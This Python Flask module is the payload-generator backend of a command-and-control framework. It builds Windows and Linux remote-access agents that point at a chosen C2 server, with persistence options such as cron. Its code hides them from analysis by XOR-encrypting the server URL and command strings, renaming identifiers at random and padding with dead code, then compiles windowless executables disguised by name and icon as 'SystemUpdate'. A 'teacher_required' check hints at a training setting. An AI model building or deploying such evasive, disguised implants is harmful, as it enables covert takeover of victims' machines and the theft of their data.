"""
C2 Framework - Payload Generator Routes
Generate Windows, Linux, and Android payloads
"""
from flask import Blueprint, request, jsonify, send_file, g
import os
import sys
import json
import secrets
import string
import logging
from io import BytesIO
import zipfile
import subprocess
import shutil
import tempfile
import base64

# Add parent directory to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from models import get_session, close_session, Log
from utils import teacher_required
from config import config
from routes.payload_source import generate_source_payload as _generate_source_payload

payload_bp = Blueprint('payload', __name__, url_prefix='/api/payload')
logger = logging.getLogger('C2-Server')

def generate_source_payload(data, platform_type):
    """Wrapper to pass required functions to payload_source"""
    return _generate_source_payload(data, platform_type, get_agent_template_content, config)


import re


def generate_random_name(length=None):
    """Generate a random valid Python identifier"""
    if length is None:
        length = secrets.randbelow(5) + 8  # 8-12 chars
    first = secrets.choice(string.ascii_lowercase + '_')
    rest = ''.join(secrets.choice(string.ascii_lowercase + string.digits + '_') for _ in range(length - 1))
    return first + rest


def _xor_encrypt_string(plaintext: str, key: bytes) -> str:
    """XOR encrypt a string and return base64-encoded result"""
    data = plaintext.encode('utf-8')
    encrypted = bytes(data[i] ^ key[i % len(key)] for i in range(len(data)))
    return base64.b64encode(encrypted).decode('utf-8')


def _encrypt_strings(code: str) -> str:
    """Replace target strings with XOR-encrypted calls to a decoder function"""
    xor_key = secrets.token_bytes(16)
    decoder_name = generate_random_name()
    key_var = generate_random_name()
    b64_alias = generate_random_name()

    # Decoder snippet injected after imports
    key_hex = xor_key.hex()
    decoder_snippet = (
        f"import base64 as {b64_alias}\n"
        f"{key_var} = bytes.fromhex('{key_hex}')\n"
        f"def {decoder_name}(s):\n"
        f"    d = {b64_alias}.b64decode(s)\n"
        f"    return bytes(d[i] ^ {key_var}[i % len({key_var})] for i in range(len(d))).decode()\n"
    )

    # Strings to encrypt (after template injection, these contain real values)
    # We find them by pattern matching quoted strings in specific contexts
    target_patterns = [
        # API endpoint paths
        '/api/agents/register',
        '/api/agents/heartbeat',
        '/api/agents/result',
        '/api/files/receive',
        # Command type strings
        'file_list', 'file_download', 'file_upload', 'file_delete',
        'file_rename', 'file_mkdir', 'terminate', 'screenshot',
        # Anti-debug strings
        'TracerPid', '/proc/self/status',
        # Identifiable strings
        'Command executed (no output)',
        'Decryption failed: ',
        'Screenshot failed: pyautogui not installed',
    ]

    # Also extract the injected SERVER_URL and AES_KEY values
    server_url_match = re.search(r'SERVER_URL\s*=\s*"([^"]+)"', code)
    aes_key_match = re.search(r'AES_KEY\s*=\s*"([^"]+)"', code)

    if server_url_match:
        target_patterns.append(server_url_match.group(1))
    if aes_key_match:
        target_patterns.append(aes_key_match.group(1))

    # Sort by length descending to avoid partial replacements
    target_patterns.sort(key=len, reverse=True)

    for target in target_patterns:
        encrypted = _xor_encrypt_string(target, xor_key)
        # Replace both single and double quoted versions
        code = code.replace(f'"{target}"', f'{decoder_name}("{encrypted}")')
        code = code.replace(f"'{target}'", f"{decoder_name}('{encrypted}')")

    # Inject decoder after the last top-level import line (not indented imports)
    lines = code.split('\n')
    last_import_idx = 0
    for i, line in enumerate(lines):
        stripped = line.strip()
        if (stripped.startswith('import ') or stripped.startswith('from ')) and not line.startswith((' ', '\t')):
            last_import_idx = i

    lines.insert(last_import_idx + 1, '\n' + decoder_snippet)
    return '\n'.join(lines)


def _rename_identifiers(code: str) -> str:
    """Rename user-defined functions, class, and config variables to random names"""

    # Functions to rename (order doesn't matter, we use word-boundary regex)
    function_names = [
        'check_debugger', 'get_system_info', 'safe_request',
        'register', 'heartbeat', 'send_result', 'run_shell', 'process_command',
    ]

    # Config variable names
    config_vars = [
        'SERVER_URL', 'POLL_INTERVAL', 'AES_KEY', 'ANTI_DEBUG',
        'AUTO_RECONNECT', 'RECONNECT_INTERVAL', 'ENCRYPTION_ENABLED', 'AGENT_ID',
    ]

    # Class name and instance
    class_names = ['AESCipher']

    # Build rename mapping
    rename_map = {}
    for name in function_names + config_vars + class_names:
        rename_map[name] = generate_random_name()

    # Also rename the cipher instance variable
    rename_map['cipher'] = generate_random_name()

    # Apply renames using word-boundary regex to avoid partial matches
    # Sort by length descending so longer names are replaced first
    for original in sorted(rename_map.keys(), key=len, reverse=True):
        replacement = rename_map[original]
        # Use word boundary to avoid replacing substrings
        # But be careful: AES.new, AES.MODE_CBC etc. should NOT be touched
        code = re.sub(r'\b' + re.escape(original) + r'\b', replacement, code)

    return code


def _insert_dead_code(code: str) -> str:
    """Insert dead code blocks and junk variables between real code lines"""

    junk_var_templates = [
        lambda: f"{generate_random_name(6)} = {secrets.randbelow(99999)}",
        lambda: f"{generate_random_name(6)} = '{generate_random_name(12)}'",
        lambda: f"{generate_random_name(6)} = [{secrets.randbelow(100)}, {secrets.randbelow(100)}, {secrets.randbelow(100)}]",
        lambda: f"{generate_random_name(6)} = True if {secrets.randbelow(100)} > {secrets.randbelow(100)} else False",
        lambda: f"{generate_random_name(6)} = bytes({secrets.randbelow(20)})",
    ]

    dead_code_blocks = [
        lambda: (
            f"if False:\n"
            f"    {generate_random_name(6)} = sum(range({secrets.randbelow(1000)}))\n"
            f"    {generate_random_name(6)} = '{generate_random_name(16)}'"
        ),
        lambda: (
            f"if 0:\n"
            f"    for {generate_random_name(4)} in range({secrets.randbelow(50)}):\n"
            f"        pass"
        ),
        lambda: (
            f"if None:\n"
            f"    {generate_random_name(6)} = {{}}\n"
            f"    {generate_random_name(6)}['{generate_random_name(5)}'] = {secrets.randbelow(9999)}"
        ),
    ]

    lines = code.split('\n')
    new_lines = []

    for i, line in enumerate(lines):
        stripped = line.strip()
        is_top_level = not line.startswith(' ') and not line.startswith('\t')
        is_def_or_class = stripped.startswith('def ') or stripped.startswith('class ')

        # Insert dead code block BEFORE top-level def/class ~30% of the time
        if is_top_level and is_def_or_class and secrets.randbelow(100) < 30:
            new_lines.append('')
            new_lines.append(secrets.choice(dead_code_blocks)())
            new_lines.append('')

        new_lines.append(line)

        # Skip insertions for lines that expect an indented block after them,
        # as well as empty lines, comments, decorators
        if not stripped or stripped.startswith('#') or stripped.startswith('@') or stripped.startswith(('"""', "'''")):
            continue
        if is_def_or_class or stripped.endswith(':'):
            continue

        # Insert junk variable at top-level ~20% of the time
        if is_top_level and secrets.randbelow(10) < 2:
            new_lines.append(secrets.choice(junk_var_templates)())

        # Add random comment ~15% of the time (only at top-level to avoid breaking indentation)
        if is_top_level and secrets.randbelow(100) < 15:
            new_lines.append(f'# {generate_random_name(20)}')

    return '\n'.join(new_lines)


def obfuscate_code(code: str) -> str:
    """Full obfuscation pipeline: string encryption, identifier renaming, dead code insertion"""
    # Step 1: Encrypt identifiable strings
    code = _encrypt_strings(code)

    # Step 2: Rename functions, variables, and class names
    code = _rename_identifiers(code)

    # Step 3: Insert dead code and junk
    code = _insert_dead_code(code)

    return code

def get_agent_template_content():
    try:
        template_path = os.path.join(
            os.path.dirname(os.path.dirname(__file__)),
            'generator', 'templates', 'linux_agent.template'
        )
        with open(template_path, 'r') as f:
            return f.read()
    except Exception as e:
        print(f"Error reading template: {e}")
        return ""

def log_payload_event(result, action, details=None):
    session = get_session()
    try:
        user_id = None
        try:
            user_id = g.current_user.get('user_id')
        except Exception:
            user_id = None

        log = Log(
            user_id=user_id,
            action_type='payload_generate',
            action=action,
            details=details,
            result=result,
            ip_address=request.remote_addr
        )
        session.add(log)
        session.commit()
    finally:
        close_session(session)

def get_linux_template_content():
    """Read the advanced linux agent template from generator/templates/"""
    try:
        template_path = os.path.join(
            os.path.dirname(os.path.dirname(__file__)),
            'generator', 'templates', 'linux_agent.template'
        )
        with open(template_path, 'r') as f:
            return f.read()
    except Exception as e:
        logger.error(f"Error reading linux template: {e}")
        return ""


def generate_linux_payload(data):
    """Generate a Linux agent payload using the advanced linux_agent.template.

    The template uses separate SERVER_IP / SERVER_PORT placeholders and
    supports persistence methods, daemonization, self-bootstrapping deps,
    and richer system-info collection.
    """
    server = data.get('server', request.host.split(':')[0])
    port = data.get('port', config.PORT)
    protocol = data.get('protocol', 'http')
    persistence = data.get('persistence', True)
    persistence_methods = data.get('persistence_methods', ['cron'])
    auto_reconnect = data.get('auto_reconnect', 0)
    encryption = data.get('encryption', True)
    reconnect_interval = data.get('reconnect_interval', 5)
    obfuscate = data.get('obfuscate', False)

    try:
        port = int(port)
    except (TypeError, ValueError):
        port = config.PORT

    if protocol not in ('http', 'https'):
        protocol = 'http'

    # Read the advanced linux agent template
    agent_code = get_linux_template_content()
    if not agent_code.strip():
        raise FileNotFoundError("linux_agent.template not found or empty")

    # Handle auto_reconnect: if int > 0 use as interval, else default
    reconnect_enabled = True
    if isinstance(auto_reconnect, int) and auto_reconnect > 0:
        reconnect_interval = auto_reconnect
        reconnect_enabled = True
    elif isinstance(auto_reconnect, bool):
        reconnect_enabled = auto_reconnect
    else:
        reconnect_enabled = True

    # Use server's AES key (agents must use same key as server)
    encryption_key = config.AES_KEY

    # Replace template placeholders
    agent_code = agent_code.replace('{{SERVER_IP}}', str(server))
    agent_code = agent_code.replace('{{SERVER_PORT}}', str(port))
    agent_code = agent_code.replace('{{PROTOCOL}}', protocol)
    agent_code = agent_code.replace('{{PERSISTENCE}}', str(persistence))
    agent_code = agent_code.replace('{{PERSISTENCE_METHODS}}', json.dumps(persistence_methods))
    agent_code = agent_code.replace('{{AUTO_RECONNECT}}', str(reconnect_enabled))
    agent_code = agent_code.replace('{{ENCRYPTION}}', str(encryption))
    agent_code = agent_code.replace('{{RECONNECT_INTERVAL}}', str(reconnect_interval))
    agent_code = agent_code.replace('{{AES_KEY}}', encryption_key)

    if obfuscate:
        agent_code = obfuscate_code(agent_code)

    # Determine output method — try to compile with PyInstaller, fall back to source

    # Try compiled binary first
    try:
        temp_dir = tempfile.mkdtemp()
        agent_path = os.path.join(temp_dir, 'agent.py')
        with open(agent_path, 'w') as f:
            f.write(agent_code)

        target_name = data.get('app_name') or 'system-update'
        # Remove extension for Linux if present
        if '.' in target_name:
            target_name = os.path.splitext(target_name)[0]

        cmd = [
            sys.executable, '-m', 'PyInstaller',
            '--onefile',
            '--clean',
            # '--noconsole', # Disabled for Linux to allow debugging output
            f'--distpath={temp_dir}',
            f'--workpath={os.path.join(temp_dir, "build")}',
            f'--specpath={temp_dir}',
            f'--name={target_name}',
            '--hidden-import=psutil',
            '--hidden-import=requests',
            '--hidden-import=Crypto',
            '--hidden-import=Crypto.Cipher',
            '--hidden-import=Crypto.Cipher.AES',
            '--hidden-import=Crypto.Util.Padding',
            '--hidden-import=psutil._pslinux',
            '--hidden-import=psutil._psposix',
            agent_path
        ]

        logger.info(f"Running Linux build: {' '.join(cmd)}")
        result = subprocess.run(cmd, check=True, cwd=temp_dir, capture_output=True, text=True)

        output_file = os.path.join(temp_dir, target_name)
        if not os.path.exists(output_file):
            raise FileNotFoundError(f"Compiled output not found: {output_file}")

        with open(output_file, 'rb') as f:
            file_data = f.read()

        shutil.rmtree(temp_dir, ignore_errors=True)

        log_payload_event('success', 'Linux payload generated (Compiled)', f'{protocol}://{server}:{port}')

        return send_file(
            BytesIO(file_data),
            as_attachment=True,
            download_name=target_name,
            mimetype='application/octet-stream'
        )

    except Exception as compile_err:
        logger.warning(f"PyInstaller compilation failed, returning source: {compile_err}")
        # Clean up temp dir if it exists
        try:
            shutil.rmtree(temp_dir, ignore_errors=True)
        except Exception:
            pass

        # Fall back to source code payload
        log_payload_event('success', 'Linux payload generated (Source)', f'{protocol}://{server}:{port}')

        filename = data.get('app_name') or 'agent_linux'
        if not filename.endswith('.py'):
            filename += '.py'

        return send_file(
            BytesIO(agent_code.encode('utf-8')),
            as_attachment=True,
            download_name=filename,
            mimetype='text/x-python'
        )


@payload_bp.route('/generate', methods=['POST'])
@teacher_required
def generate_payload():
    """Generate payload for specified platform"""
    try:
        data = request.get_json() or {}
        platform_type = (data.get('platform') or 'windows').lower()

        if platform_type == 'android':
            return jsonify({'error': 'Android payload generation is disabled for now.'}), 400

        if platform_type not in ('windows', 'linux'):
            return jsonify({'error': f'Unsupported platform: {platform_type}'}), 400

        # Use the advanced linux payload generator for linux
        if platform_type == 'linux':
            return generate_linux_payload(data)

        return generate_compiled_agent(data, platform_type)
    except Exception as e:
        logger.exception("Payload generation failed")
        try:
            log_payload_event(
                result='failure',
                action='Payload generation failed',
                details=str(e)
            )
        except Exception:
            pass
        return jsonify({'error': 'Payload generation failed', 'details': str(e)}), 500

def generate_compiled_agent(data, platform_type):
    server = data.get('server', request.host.split(':')[0])
    port = data.get('port', config.PORT)
    # persistence = data.get('persistence', True) # Typically handled in agent logic directly now
    protocol = data.get('protocol', 'http')
    obfuscate = data.get('obfuscate', False)

    # New Features
    anti_debug = data.get('anti_debug', False)
    encryption_enabled = data.get('encryption', True)
    auto_reconnect = data.get('auto_reconnect', 0) # 0 = disabled, >0 = interval
    icon_data = data.get('icon_data') # Base64 string

    if not server:
        raise ValueError("Server address is required")

    # Check if cross-compilation is needed
    import platform as platform_module
    host_os = platform_module.system().lower()

    # If trying to build Windows on Linux without Wine, return Python source instead
    if platform_type == 'windows' and host_os == 'linux':
        import shutil
        if not shutil.which('wine'):
            logger.warning("Wine not installed, returning Python source for Windows instead of EXE")
            return generate_source_payload(data, platform_type)

    try:
        port = int(port)
    except (TypeError, ValueError):
        port = config.PORT

    if protocol not in ('http', 'https'):
        protocol = 'http'

    # Use server's AES key (agents must use same key as server)
    encryption_key = config.AES_KEY
    
    # Read template
    agent_code = get_agent_template_content()
    if not agent_code.strip():
        raise FileNotFoundError("agent_template.py not found or empty")
    
    # Inject Config
    # Replaces placeholders
    agent_code = agent_code.replace('{{SERVER_URL}}', f"{protocol}://{server}:{port}")
    agent_code = agent_code.replace('{{POLL_INTERVAL}}', '5')
    agent_code = agent_code.replace('{{AES_KEY}}', encryption_key)
    agent_code = agent_code.replace('{{ANTI_DEBUG}}', str(anti_debug))
    
    # Auto Reconnect Logic
    reconnect_enabled = auto_reconnect > 0
    agent_code = agent_code.replace('{{AUTO_RECONNECT}}', str(reconnect_enabled))
    agent_code = agent_code.replace('{{RECONNECT_INTERVAL}}', str(auto_reconnect if reconnect_enabled else 10))
    agent_code = agent_code.replace('{{ENCRYPTION_ENABLED}}', str(encryption_enabled))
    
    if obfuscate:
        agent_code = obfuscate_code(agent_code)
        
    # ==========================================
    # Server-Side Compilation using PyInstaller
    # ==========================================
    
    # Use mkdtemp instead of TemporaryDirectory context manager to handle cleanup manually
    temp_dir = tempfile.mkdtemp()
    try:
        agent_path = os.path.join(temp_dir, 'agent.py')
        with open(agent_path, 'w') as f:
            f.write(agent_code)
            
        # Icon handling
        icon_path = None
        if icon_data and platform_type == 'windows':
            try:
                # Remove header if present (data:image/x-icon;base64,...)
                if ',' in icon_data:
                    icon_data = icon_data.split(',')[1]
                
                icon_bytes = base64.b64decode(icon_data)
                icon_path = os.path.join(temp_dir, 'icon.ico')
                with open(icon_path, 'wb') as icon_file:
                    icon_file.write(icon_bytes)
            except Exception as e:
                logger.error(f"Failed to process icon: {e}")

        # Build PyInstaller Command
        # Assuming PyInstaller is installed in the server's environment
        cmd = [
            sys.executable, '-m', 'PyInstaller',
            '--onefile',
            '--clean',
            '--noconsole',
            f'--distpath={temp_dir}',
            f'--workpath={os.path.join(temp_dir, "build")}',
            f'--specpath={temp_dir}'
        ]
        
        target_name = data.get('app_name') or 'SystemUpdate'
        if platform_type == 'windows' and not target_name.endswith('.exe'):
            target_name += '.exe'
        elif platform_type == 'linux' and '.' in target_name:
            # Remove extension for Linux if present
            target_name = os.path.splitext(target_name)[0]
        
        cmd.append(f'--name={os.path.splitext(target_name)[0]}')
        
        if icon_path:
            cmd.append(f'--icon={icon_path}')
            
        cmd.append(agent_path)
        
        logger.info(f"Running build command: {' '.join(cmd)}")
        
        try:
            # Run compilation
            result = subprocess.run(cmd, check=True, cwd=temp_dir, capture_output=True, text=True)

            # Log PyInstaller output for debugging
            if result.stdout:
                logger.info(f"PyInstaller stdout: {result.stdout[-500:]}")  # Last 500 chars

            # Find the output file - check multiple locations
            output_file = os.path.join(temp_dir, target_name)

            # If not found, list directory contents to debug
            if not os.path.exists(output_file):
                logger.error(f"Expected output file not found: {output_file}")
                logger.error(f"Temp directory contents: {os.listdir(temp_dir)}")

                # Check if file exists without extension (Linux)
                name_without_ext = os.path.splitext(target_name)[0]
                alt_output = os.path.join(temp_dir, name_without_ext)

                if os.path.exists(alt_output):
                    logger.info(f"Found output file without extension: {alt_output}")
                    output_file = alt_output
                    target_name = name_without_ext
                else:
                    # List all files in temp_dir
                    all_files = []
                    for root, dirs, files in os.walk(temp_dir):
                        for f in files:
                            all_files.append(os.path.join(root, f))
                    logger.error(f"All files in temp_dir: {all_files}")
                    raise Exception(f"Compilation output file not found. Expected: {output_file}, Directory contents: {os.listdir(temp_dir)}")

            # We need to read it into memory because temp_dir will be deleted
            with open(output_file, 'rb') as f:
                file_data = f.read()

            # Log success
            log_payload_event('success', f'{platform_type.capitalize()} payload generated (Compiled)')

            return send_file(
                BytesIO(file_data),
                as_attachment=True,
                download_name=target_name,
                mimetype='application/octet-stream'
            )

        except subprocess.CalledProcessError as e:
            logger.error(f"PyInstaller failed with code {e.returncode}")
            stderr_output = e.stderr if e.stderr else 'No error output'
            stdout_output = e.stdout if e.stdout else 'No standard output'
            logger.error(f"stderr: {stderr_output}")
            logger.error(f"stdout: {stdout_output}")
            raise Exception(f"Compilation failed: {stderr_output}")

    finally:
        # Robust cleanup
        if os.path.exists(temp_dir):
            try:
                shutil.rmtree(temp_dir, ignore_errors=True)
            except Exception as e:
                logger.warning(f"Failed to cleanup temp dir {temp_dir}: {e}")

def generate_android_config(data):
    server = data.get('server', request.host.split(':')[0])
    port = data.get('port', config.PORT)
    app_name = data.get('app_name', 'System Update')
    package_name = data.get('package_name', 'com.android.systemupdate')
    
    config_data = {
        'server': server,
        'port': port,
        'app_name': app_name,
        'package_name': package_name,
        'note': 'Use with Android Project Template'
    }
    
    # Log
    log_payload_event('success', 'Android config generated')

    # Return as JSON file
    return jsonify(config_data)
